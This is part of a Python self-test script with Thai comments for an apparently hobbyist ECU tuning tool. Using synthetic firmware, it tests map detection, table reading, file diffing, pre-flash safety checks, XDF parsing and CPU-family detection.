        # สร้าง firmware จำลอง: flash ว่าง + ตาราง 16x16 กลางไฟล์
        fw = bytearray([0xFF]) * 4096
        fw[0:5] = b"PARFW"
        base = 1024
        for r in range(16):
            for c in range(16):
                fw[base + r * 16 + c] = 0x80 + r * 4 + c // 2
        stock = os.path.join(ecu_dir, "stock.bin")
        with open(stock, "wb") as fh:
            fh.write(fw)

        # ไฟล์จูน: ดันค่าแถว 4-7 ขึ้น 6
        tuned = bytearray(fw)
        for r in range(4, 8):
            for c in range(16):
                idx = base + r * 16 + c
                tuned[idx] = min(255, tuned[idx] + 6)
        tuned_path = os.path.join(ecu_dir, "tuned.bin")
        with open(tuned_path, "wb") as fh:
            fh.write(tuned)

        # --- อ่านไฟล์ ---
        fp = ecutune.fingerprint(stock)
        report.check("อ่าน fingerprint ได้", fp["size"] == 4096)
        report.check("รู้ว่าเป็น bin", fp["kind"] == "bin")
        report.check("เจอ marker PARFW", any(i["value"] == "PARFW" for i in fp["ecu_ids"]))
        report.check("บอกขนาดมาตรฐานได้", "4 KB" in fp["standard_class"])

        # --- hex dump (ไม่ใช่ Intel HEX) ---
        hex_path = os.path.join(ecu_dir, "stock.hex")
        with open(hex_path, "w", encoding="ascii") as fh:
            fh.write(bytes(fw).hex())
        fp_hex = ecutune.fingerprint(hex_path)
        report.check("อ่าน .hex แบบ ASCII hex dump ได้", fp_hex["kind"] == "hex")
        report.check(".hex ถอดออกมาได้ขนาดเท่า .bin", fp_hex["size"] == fp["size"])

        # --- ไฟล์ว่าง/ไฟล์ไม่มี ---
        empty = os.path.join(ecu_dir, "empty.bin")
        open(empty, "wb").close()
        try:
            ecutune.read_firmware(empty)
            report.check("ไฟล์ 0 ไบต์ ต้องไม่ผ่าน", False)
        except ecutune.EcuFileError:
            report.check("ไฟล์ 0 ไบต์ ถูกปฏิเสธพร้อมเหตุผล", True)
        try:
            ecutune.read_firmware(os.path.join(ecu_dir, "ไม่มีจริง.bin"))
            report.check("ไฟล์ไม่มี ต้องไม่ผ่าน", False)
        except ecutune.EcuFileError:
            report.check("ไฟล์ที่ไม่มี ถูกปฏิเสธ", True)

        # --- หาแผนที่: ต้องเจอตารางจริง และต้องไม่หลง flash ว่าง ---
        found = ecutune.find_maps(stock)
        offsets = [m["offset"] for m in found["maps"]]
        report.check("เจอตารางที่ฝังไว้ (offset 1024)", 1024 in offsets)
        report.check("เดาขนาดตาราง 16x16 ถูก", found["best"]["rows"] == 16
                     and found["best"]["cols"] == 16)
        report.check("ไม่นับ flash ว่าง (offset 0) เป็นแผนที่", 0 not in offsets)
        report.check("ไม่ปล่อย map ปลอมหลายอันซ้ำ ๆ", len(found["maps"]) == 1)

        # --- flash ว่างล้วน ต้องไม่เจออะไรเลย ---
        blank = os.path.join(ecu_dir, "blank.bin")
        with open(blank, "wb") as fh:
            fh.write(bytes([0xFF]) * 4096)
        report.check("flash ว่างล้วน → ไม่มีแผนที่", not ecutune.find_maps(blank)["maps"])

        # --- อ่านตารางเป็นตัวเลข ---
        table = ecutune.read_table_from_file(stock, base, 16, 16)
        report.check("อ่านตารางได้ 16 แถว", len(table) == 16 and len(table[0]) == 16)
        report.check("ค่าแรกของตารางถูก", table[0][0] == 0x80)
        stats = ecutune.table_stats(table)
        report.check("สรุปตาราง (min/max) ถูก", stats["min"] == 128 and stats["max"] == 195)
        csv_path = os.path.join(ecu_dir, "fuel.csv")
        ecutune.export_table_csv(table, csv_path)
        report.check("ส่งออก CSV ได้", os.path.getsize(csv_path) > 100)

        # --- เทียบสองไฟล์ ---
        d = ecutune.diff_files(stock, tuned_path)
        report.check("เทียบแล้วเจอว่าต่างกัน", not d["identical"])
        report.check("นับไบต์ที่ต่างถูก (4 แถว × 16)", d["diff_bytes"] == 64)
        report.check("บอกทิศทางว่าขึ้น", d["regions"][0]["direction"] == "ขึ้น")
        same = ecutune.diff_files(stock, stock)
        report.check("เทียบไฟล์เดียวกัน → เหมือนกันทุกไบต์", same["identical"])

        # --- เช็คก่อนแฟลช ---
        ok_check = ecutune.pre_flash_check(stock, tuned_path)
        report.check("ไฟล์ถูกต้อง → ผ่านการตรวจ", ok_check["ok"])
        report.check("เตือนเรื่อง checksum เสมอ", any("checksum" in w for w in ok_check["warnings"]))

        wrong = os.path.join(ecu_dir, "wrong.bin")
        with open(wrong, "wb") as fh:
            fh.write(bytes(tuned)[:2048])
        bad = ecutune.pre_flash_check(stock, wrong)
        report.check("ขนาดไม่เท่า → ห้ามแฟลช", not bad["ok"])
        report.check("บอกเหตุผลว่าขนาดไม่เท่า",
                     any("ขนาด" in b for b in bad["blockers"]))
        blank_check = ecutune.pre_flash_check(stock, blank)
        report.check("ไฟล์จูนว่างเปล่า → ห้ามแฟลช", not blank_check["ok"])

        # --- คลังความรู้ ECU ---
        known = ecutune.lookup_ecu("38770-K1M-T01")
        report.check("ค้น ECU ที่รู้จักได้", known and known["model"] == "PCX 150")
        report.check("ECU ที่ไม่รู้จัก → คืน None (ไม่เดา)",
                     ecutune.lookup_ecu("99999-XXX-XXX") is None)

        # --- บันทึกงานจูน ---
        rec = ecutune.session_record("PCX150 ลูกค้าA", stock, tuned_path, "เพิ่มน้ำมันกลาง")
        report.check("สร้างบันทึกงานจูนได้", rec["summary"]["diff_bytes"] == 64)
        saved = ecutune.save_session(rec, ecu_dir)
        report.check("บันทึกงานจูนลงไฟล์ได้", os.path.getsize(saved) > 50)
        sessions = ecutune.load_sessions(ecu_dir)
        report.check("อ่านประวัติงานจูนกลับมาได้", len(sessions) == 1)
        report.check("ประวัติเก็บชื่องาน/หมายเหตุครบ",
                     sessions[0]["job"] == "PCX150 ลูกค้าA"
                     and "กลาง" in sessions[0]["notes"])

        # --- ช่วยแยก path ที่ชื่องานมีเว้นวรรค ---
        import main as main_mod
        parts = ["PCX150", "ลูกค้าA", stock, tuned_path, "เพิ่มน้ำมัน"]
        report.check("หา path คู่แรกที่ไฟล์มีจริงได้", main_mod._find_path_pair(parts) == 2)
    finally:
        import shutil as _sh

        _sh.rmtree(ecu_dir, ignore_errors=True)


    # ---------------- 11ฉ) อ่าน .xdf (คำจำกัดความตารางจาก TunerPro) ----------------
    print("\n[11ฉ] อ่าน .xdf: เลิกเดาตาราง ใช้คำจำกัดความจริง")
    import xdf as xdfmod

    xdf_dir = tempfile.mkdtemp(prefix="xdf_")
    try:
        # ---------- XDF ตัวอย่างแบบ TunerPro XML 1.60 ----------
        # จำลองของจริง: 16-bit little-endian, 29 แถว × 25 คอลัมน์,
        # แกน x ไม่มี indexcount (มีแต่ mmedrowcount)
        sample_xdf = os.path.join(xdf_dir, "TEST-ECU.xdf")
        xml = """<!-- Written 02/10/2021 13:04:19 -->
<XDFFORMAT version="1.60">
  <XDFHEADER>
    <flags>0x1</flags>
    <description>Test ECU</description>
    <BASEOFFSET offset="0" subtract="0" />
    <DEFAULTS datasizeinbits="8" sigdigits="2" outputtype="1" signed="0" lsbfirst="1" float="0" />
    <CATEGORY index="0x1" name="Fuel" />
    <CATEGORY index="0x2" name="Ignition" />
  </XDFHEADER>
  <XDFTABLE uniqueid="0x1">
    <title>RPM Breakpoints</title>
    <CATEGORYMEM index="0" category="1" />
    <XDFAXIS id="x" uniqueid="0x0">
      <EMBEDDEDDATA mmedelementsizebits="8" mmedmajorstridebits="-32" />
      <indexcount>1</indexcount>
      <MATH equation="X"><VAR id="X" /></MATH>
    </XDFAXIS>
    <XDFAXIS id="y" uniqueid="0x0">
      <EMBEDDEDDATA mmedelementsizebits="8" mmedmajorstridebits="-32" />
      <indexcount>3</indexcount>
      <MATH equation="X"><VAR id="X" /></MATH>
    </XDFAXIS>
    <XDFAXIS id="z" uniqueid="0x0">
      <EMBEDDEDDATA mmedtypeflags="0x02" mmedaddress="0x10" mmedelementsizebits="16" mmedrowcount="3" mmedmajorstridebits="0" />
      <units>rpm</units>
      <MATH equation="X/3.64081"><VAR id="X" /></MATH>
    </XDFAXIS>
  </XDFTABLE>
  <XDFTABLE uniqueid="0x2">
    <title>Ignition 1-6</title>
    <CATEGORYMEM index="0" category="2" />
    <XDFAXIS id="x" uniqueid="0x0">
      <EMBEDDEDDATA mmedelementsizebits="8" mmedmajorstridebits="-32" />
      <MATH equation="X"><VAR id="X" /></MATH>
    </XDFAXIS>
    <XDFAXIS id="y" uniqueid="0x0">
      <EMBEDDEDDATA mmedelementsizebits="8" mmedmajorstridebits="-32" />
      <MATH equation="X"><VAR id="X" /></MATH>
    </XDFAXIS>
    <XDFAXIS id="z" uniqueid="0x0">
      <EMBEDDEDDATA mmedtypeflags="0x02" mmedaddress="0x30" mmedelementsizebits="16" mmedrowcount="2" mmedmajorstridebits="0" />
      <units>deg BTDC</units>
      <MATH equation="X * 0.3572 - 15.72"><VAR id="X" /></MATH>
    </XDFAXIS>
  </XDFTABLE>
</XDFFORMAT>
"""
        with open(sample_xdf, "w", encoding="utf-8") as fh:
            fh.write(xml)

        d = xdfmod.load(sample_xdf)
        report.check("อ่าน .xdf XML ได้", d.version == "1.60")
        report.check("อ่านชื่อ ECU ได้", d.title == "Test ECU")
        report.check("นับตารางถูก (2 ตาราง)", len(d.tables) == 2)
        report.check("อ่านหมวดได้ (Fuel, Ignition)",
                     d.categories() == ["Fuel", "Ignition"])
        report.check("ค้นตารางด้วยชื่อได้", len(d.find("ignition")) == 1)
        report.check("ค้นชื่อที่ไม่มี → ไม่เจอ", d.find("turbo") == [])

        # ---------- ขนาดตาราง: mmedrowcount ต้องชนะ indexcount ----------
        ign = d.find("ignition")[0]
        report.check("ขนาดตาราง 16-bit 2 แถว 1 คอลัมน์", ign.rows == 2)
        report.check("รู้ว่าเป็น 16-bit (2 ไบต์/ช่อง)", ign.bytes_per_cell == 2)
        report.check("รู้ว่าเป็น little-endian", ign.byte_order == "little")

        # ---------- สมการแปลง ----------
        report.check("แปลงสมการ X ได้", xdfmod.parse_math("X") == (1.0, 0.0))
        report.check("แปลงสมการ X/3.64081 ได้",
                     xdfmod.parse_math("X/3.64081") == (1.0 / 3.64081, 0.0))
        report.check("แปลงสมการ X*0.3572-15.72 ได้",
                     xdfmod.parse_math("X * 0.3572 - 15.72") == (0.3572, -15.72))
        report.check("สมการซับซ้อน → ไม่เดา (คืน None)",
                     xdfmod.parse_math("X*X+log(X)") is None)

        # ---------- อ่านค่าจริงจาก .bin ----------
        fw_path = os.path.join(xdf_dir, "test.bin")
        fw = bytearray(256)
        # RPM 3 ค่า × 16-bit LE: 3057, 4004, 5097 → /3.64081 ≈ 840, 1100, 1400
        for i, raw in enumerate([3057, 4004, 5097]):
            fw[0x10 + i * 2 : 0x12 + i * 2] = raw.to_bytes(2, "little")
        # Ignition 2 ค่า: raw 70, 100 → ×0.3572-15.72 = 9.29, 20.00
        for i, raw in enumerate([70, 100]):
            fw[0x30 + i * 2 : 0x32 + i * 2] = raw.to_bytes(2, "little")
        with open(fw_path, "wb") as fh:
            fh.write(fw)

        fw_data, _ = ecutune.read_firmware(fw_path)
        rpm_data = xdfmod.read_table_data(fw_data, d.tables[0])
        flat_rpm = [v for row in rpm_data["scaled"] for v in row]
        report.check("อ่านค่า 16-bit little-endian ถูก", flat_rpm[0] == round(3057 / 3.64081, 6))
        report.check("ค่า RPM ออกมาใกล้ 840", abs(flat_rpm[0] - 840) < 1)
        report.check("ค่า RPM เรียงขึ้น", flat_rpm[1] > flat_rpm[0])

        ign_data = xdfmod.read_table_data(fw_data, ign)
        flat_ign = [v for row in ign_data["scaled"] for v in row]
        report.check("แปลงค่าไฟจุดด้วยสมการถูก",
                     abs(flat_ign[0] - (70 * 0.3572 - 15.72)) < 0.001)

        # ---------- ตารางที่เกินขอบไฟล์ → ต้องไม่คืนค่าขยะ ----------
        small = os.path.join(xdf_dir, "small.bin")
        with open(small, "wb") as fh:
            fh.write(bytes(16))
        small_data, _ = ecutune.read_firmware(small)
        try:
            xdfmod.read_table_data(small_data, d.tables[1])
            report.check("ตารางเกินขอบไฟล์ ต้องไม่ผ่าน", False)
        except xdfmod.XdfError:
            report.check("ตารางเกินขอบไฟล์ → บอกเหตุผล ไม่คืนค่าขยะ", True)

        # ---------- XDF ไบนารี (TunerPro รุ่นใหม่) ----------
        bin_xdf = os.path.join(xdf_dir, "binary.xdf")
        with open(bin_xdf, "wb") as fh:
            fh.write(b"\x05\x22\x97\x00" + bytes(100))
        try:
            xdfmod.load(bin_xdf)
            report.check("XDF ไบนารี ต้องไม่ผ่าน", False)
        except xdfmod.XdfError as exc:
            report.check("XDF ไบนารี → บอกวิธีแก้ (Save As XML)", "Save As" in str(exc))

        # ---------- ไฟล์ที่ไม่ใช่ XDF ----------
        not_xdf = os.path.join(xdf_dir, "not.xdf")
        with open(not_xdf, "w", encoding="utf-8") as fh:
            fh.write("hello world")
        try:
            xdfmod.load(not_xdf)
            report.check("ไฟล์ที่ไม่ใช่ XDF ต้องไม่ผ่าน", False)
        except xdfmod.XdfError:
            report.check("ไฟล์ที่ไม่ใช่ XDF ถูกปฏิเสธ", True)
    finally:
        import shutil as _sh

        _sh.rmtree(xdf_dir, ignore_errors=True)


    # ---------------- 11ช) ตรวจ CPU ของ firmware (cpuid) ----------------
    print("\n[11ช] ตรวจ CPU: บอกตระกูลโปรเซสเซอร์ในไฟล์ ECU")
    import cpuid as cpuidmod

    cpu_dir = tempfile.mkdtemp(prefix="cpuid_")
    try:
        # --- pattern parser ---
        p1 = cpuidmod.parse_pattern("000B 0009")
        report.check("แปลง pattern ตรงตัวได้", p1.length == 4)
        report.check("pattern ตรงตัวมี fixed bits ครบ", p1.fixed_bits == 32)
        p2 = cpuidmod.parse_pattern("4F??")
        report.check("pattern มี wildcard ได้", p2.fixed_bits == 8)
        p3 = cpuidmod.parse_pattern("[40/F0]0B")
        # [40/F0] = mask F0 (4 บิต) + 0B เต็มไบต์ (8 บิต) = 12
        report.check("pattern แบบ mask ได้", p3.length == 2 and p3.fixed_bits == 12)

        try:
            cpuidmod.parse_pattern("ABC")
            report.check("pattern hex ไม่ครบคู่ ต้องไม่ผ่าน", False)
        except ValueError:
            report.check("pattern hex ไม่ครบคู่ ถูกปฏิเสธ", True)

        try:
            cpuidmod.parse_pattern("[FF/0F]")
            report.check("pattern ค่าอยู่นอก mask ต้องไม่ผ่าน", False)
        except ValueError:
            report.check("pattern ค่าอยู่นอก mask ถูกปฏิเสธ (กัน DB เพี้ยน)", True)

        # --- ฐานข้อมูล ---
        archs = cpuidmod.load_database()
        report.check("โหลดฐานข้อมูล CPU ได้", len(archs) >= 30)
        report.check("มีตระกูลที่ใช้ใน Honda จริง (m16c)",
                     any(a.id == "m16c" for a in archs))
        report.check("มีตระกูล H8 (ECU Honda บางรุ่น)",
                     any(a.id == "h8" for a in archs))
        report.check("มีตระกูล V850 (ECU รถใหญ่)",
                     any(a.id == "v850" for a in archs))

        # --- Poisson surprise (หัวใจของการให้คะแนน) ---
        report.check("Poisson surprise: เจอเท่าที่คาด → 0",
                     cpuidmod._poisson_surprise(5, 5.0) == 0.0)
        report.check("Poisson surprise: เจอน้อยกว่าคาด → 0",
                     cpuidmod._poisson_surprise(1, 10.0) == 0.0)
        s_hi = cpuidmod._poisson_surprise(100, 2.0)
        report.check("Poisson surprise: เจอมากกว่าคาดมาก → ค่าสูง", s_hi > 20)
        report.check("Poisson surprise: เพิ่มขึ้นตามจำนวนที่เจอ",
                     cpuidmod._poisson_surprise(200, 2.0) > s_hi)

        # --- active bytes: flash ว่างต้องไม่ถูกนับ ---
        blank = bytes([0xFF]) * 4096
        act_blank, _f = cpuidmod.active_bytes(blank)
        report.check("flash ว่างล้วน → active = 0", act_blank == 0)

        mixed = bytes([0xFF]) * 2048 + bytes(range(256)) * 8
        act_mixed, freq_mixed = cpuidmod.active_bytes(mixed)
        report.check("ไฟล์ที่มีทั้งโค้ดและ flash ว่าง → active นับเฉพาะส่วนมีข้อมูล",
                     0 < act_mixed <= 2048)
        report.check("ความถี่ไบต์ normalize เป็น ~1.0",
                     abs(sum(freq_mixed.values()) - 1.0) < 0.01)

        # --- ไฟล์ที่ต้องตอบ "ไม่ทราบ" ---
        r_blank = cpuidmod.detect("blank.bin", blank)
        report.check("flash ว่างทั้งไฟล์ → ตอบไม่ทราบ", not r_blank["ok"])
        report.check("ตอบไม่ทราบพร้อมเหตุผล (ไม่ปล่อยผ่านเงียบ)", bool(r_blank["reason"]))

        small = bytes([0x12, 0x34]) * 10
        r_small = cpuidmod.detect("small.bin", small)
        report.check("ไฟล์เล็กเกินไป → ตอบไม่ทราบ", not r_small["ok"])

        # ไฟล์ที่ไม่มี: detect() คืน "ไม่ทราบ" พร้อมเหตุผล (ไม่โยน exception)
        # — AI Again ต้องไม่พังเมื่อผู้ใช้พิมพ์ path ผิด
        r_missing = cpuidmod.detect("/nonexistent/path.bin")
        report.check("ไฟล์ที่ไม่มี → ตอบไม่ทราบ ไม่พัง", not r_missing["ok"])
        report.check("ไฟล์ที่ไม่มี → บอกว่าไม่พบไฟล์",
                     "ไม่พบไฟล์" in r_missing["reason"])

        # --- ตรวจ CPU จริง: สร้างโค้ด M16C จำลอง ---
        # คำสั่ง M16C จริงผสมกัน: enter/exitd (7CF2/7DF2), fclr I (EB65),
        # jsr.w (F5 xx xx) กระโดดไปจุดเริ่มฟังก์ชัน, rts (F3)
        code = bytearray()
        func_starts = []
        # 40 ฟังก์ชัน: enter ... jsr ... rts
        for i in range(40):
            func_starts.append(len(code))
            code += b"\x7C\xF2\x00"        # enter #0
            for _j in range(3):
                code += b"\xEB\x65"          # fclr I
                code += b"\xEB\x64"          # fset I
            # jsr.w rel16 ไปยังฟังก์ชันถัดไป (คำนวณ rel ให้ถูก)
            here = len(code)
            target = func_starts[0] if i == 39 else func_starts[-1] + 16
            rel = (target - (here + 1)) & 0xFFFF
            code += b"\xF5" + rel.to_bytes(2, "little")
            code += b"\x7D\xF2"              # exitd
            code += b"\xF3"                   # rts
        # เติมให้ถึง 8 KB ขั้นต่ำด้วยโค้ดเดิมซ้ำ (ไม่ใช่ fill)
        while len(code) < 9000:
            code += code[:200]

        r_m16c = cpuidmod.detect("fake-m16c.bin", bytes(code))
        report.check("ตรวจโค้ด M16C จำลอง → m16c", r_m16c["cpu"] == "m16c")
        report.check("บอกความมั่นใจระดับสูง (>60%)", r_m16c["confidence"] > 60)
        report.check("บอกภาษา Ghidra ให้ด้วย", bool(r_m16c.get("ghidra")))
        report.check("มีหลักฐาน call landing",
                     any(d.get("role") == "call" for d in r_m16c["candidates"][0]["details"]))

        # --- ผลต้องเป็น deterministic ---
        r_again = cpuidmod.detect("fake-m16c.bin", bytes(code))
        report.check("ตรวจซ้ำได้ผลเดิม (deterministic)",
                     r_again["cpu"] == r_m16c["cpu"]
                     and r_again["confidence"] == r_m16c["confidence"])

        # --- ห้ามบอกว่าเป็น CPU อื่นเมื่อหลักฐานอ่อน ---
        random_bytes = bytes((i * 37 + 11) % 256 for i in range(9000))
        r_rand = cpuidmod.detect("noise.bin", random_bytes)
        report.check("ข้อมูลสุ่ม → ไม่ฟันธงเป็น CPU ใด", r_rand["cpu"] is None
                     or r_rand["confidence"] < 60)
    finally:
        import shutil as _sh

        _sh.rmtree(cpu_dir, ignore_errors=True)



def run() -> int:
    """รันชุดทดสอบทั้งหมดในโฟลเดอร์ชั่วคราว คืน exit code"""
    original_dir = C.MEMORY_DIR
    temp_dir = tempfile.mkdtemp(prefix="ai_again_selftest_")
    print("=" * 58)
    print("  AI AGAIN v2 — SELF TEST")
    print("=" * 58)
    print(f"  โฟลเดอร์ทดสอบ: {temp_dir}")

    report = Report()
    try:
        db = _fresh_db(temp_dir)
        _run_suites(db, report, temp_dir)
    except Exception:  # noqa: BLE001 — โชว์ stack trace ให้เห็นจุดพัง
        traceback.print_exc()
        report.failed.append("เกิด exception ระหว่างทดสอบ")
    finally:
        shutil.rmtree(temp_dir, ignore_errors=True)
        # คืนค่าโฟลเดอร์เดิม
        C.MEMORY_DIR = original_dir
        C.MEMORY_PATH = os.path.join(original_dir, "memory.json")
        C.KNOWLEDGE_PATH = os.path.join(original_dir, "knowledge.json")
        C.SKILLS_PATH = os.path.join(original_dir, "skills.json")
        C.USER_PATH = os.path.join(original_dir, "user.json")
        C.BACKUP_PATH = os.path.join(original_dir, "knowledge_backup.txt")

    print("\n" + "=" * 58)
    total = report.passed + len(report.failed)
    if report.failed:
        print(f"  ผลลัพธ์: ผ่าน {report.passed}/{total} — ล้มเหลว {len(report.failed)}")
        for name in report.failed:
            print(f"    ❌ {name}")
        print("=" * 58)
        return 1
    print(f"  ผลลัพธ์: ผ่านทั้งหมด {report.passed}/{total} ✅")
    print("=" * 58)
    return 0


if __name__ == "__main__":
    raise SystemExit(run())
